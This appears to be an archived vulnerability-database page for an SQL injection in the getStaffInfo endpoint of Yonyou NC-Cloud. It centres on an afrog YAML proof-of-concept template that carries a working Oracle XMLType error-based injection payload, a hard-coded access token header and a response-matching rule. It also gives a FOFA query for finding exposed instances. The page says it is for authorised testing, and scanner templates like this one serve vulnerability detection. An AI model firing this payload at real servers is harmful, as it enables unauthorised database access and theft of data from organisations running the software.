---
title: 'yonyou-nc-cloud-getStaffInfo-sqli: Yonyou NC-Cloud getStaffInfo SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Yonyou NC-Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-cloud-getStaffInfo-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ezuqRozWsUxI3_KzcOuACrJffRjqT0QXr6FZPo-TVLntBSSmi111BuLlEMwg9tbqyn4_R9whW8WX9O3VmS3Bzgly8qouHfqIS44XqC3QC1N-AvVkZAk
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3getStaffInfo%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137298182
- https://axsec.blog.csdn.net/article/details/144562493
- https://www.6cloudtech.com/portal/article/index/id/1436.html
- https://github.com/Sec-Fork/POC-20250106
- https://cn-sec.com/archives/tag/%E7%94%A8%E5%8F%8B
---

# yonyou-nc-cloud-getStaffInfo-sqli: Yonyou NC-Cloud getStaffInfo SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ezuqRozWsUxI3_KzcOuACrJffRjqT0QXr6FZPo-TVLntBSSmi111BuLlEMwg9tbqyn4_R9whW8WX9O3VmS3Bzgly8qouHfqIS44XqC3QC1N-AvVkZAk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yonyou NC-Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yonyou NC-Cloud getStaffInfo interface has a SQL injection vulnerability.The vulnerability allows attackers to execute arbitrary SQL statements through maliciously crafted requests.FOFA: app="用友-NC-Cloud"

## PoC

```yaml
id: yonyou-nc-cloud-getStaffInfo-sqli
info:
  name: Yonyou NC-Cloud getStaffInfo SQL Injection
  author: ZacharyZcR
  severity: critical
  verified: true
  description: |
    Yonyou NC-Cloud getStaffInfo interface has a SQL injection vulnerability.
    The vulnerability allows attackers to execute arbitrary SQL statements through maliciously crafted requests.
    FOFA: app="用友-NC-Cloud"
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3getStaffInfo%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: yonyou,nc,nc-cloud,sqli
  created: 2024/12/30

rules:
  r0:
    request:
      method: GET
      path: /ncchr/attendstaff/getStaffInfo?id=1%27%29+AND+2787%3D%28SELECT+UPPER%28XMLType%28CHR%2860%29%7C%7CCHR%2858%29%7C%7CCHR%28113%29%7C%7CCHR%28122%29%7C%7CCHR%28122%29%7C%7CCHR%28122%29%7C%7CCHR%28113%29%7C%7C%28SELECT+%28CASE+WHEN+%282787%3D2787%29+THEN+1+ELSE+0+END%29+FROM+DUAL%29%7C%7CCHR%28113%29%7C%7CCHR%28122%29%7C%7CCHR%28113%29%7C%7CCHR%28122%29%7C%7CCHR%28113%29%7C%7CCHR%2862%29%29%29+FROM+DUAL%29--+gPZR
      headers:
        accessTokenNcc: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyaWQiOiIxIn0.F5qVK-ZZEgu3WjlzIANk2JXwF49K5cBruYMnIOxItOQ
    expression: response.status == 500 && response.body.bcontains(b'qzzzq1qzqzq')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-nc-cloud-getstaffinfo-sqli-yonyou-nc-cloud-getstaffinfo-sql-injection.yaml`](../../pocs/2025/2025_yonyou-nc-cloud-getstaffinfo-sqli-yonyou-nc-cloud-getstaffinfo-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-cloud-getStaffInfo-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3getStaffInfo%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137298182
- https://axsec.blog.csdn.net/article/details/144562493
- https://www.6cloudtech.com/portal/article/index/id/1436.html
- https://github.com/Sec-Fork/POC-20250106
- https://cn-sec.com/archives/tag/%E7%94%A8%E5%8F%8B
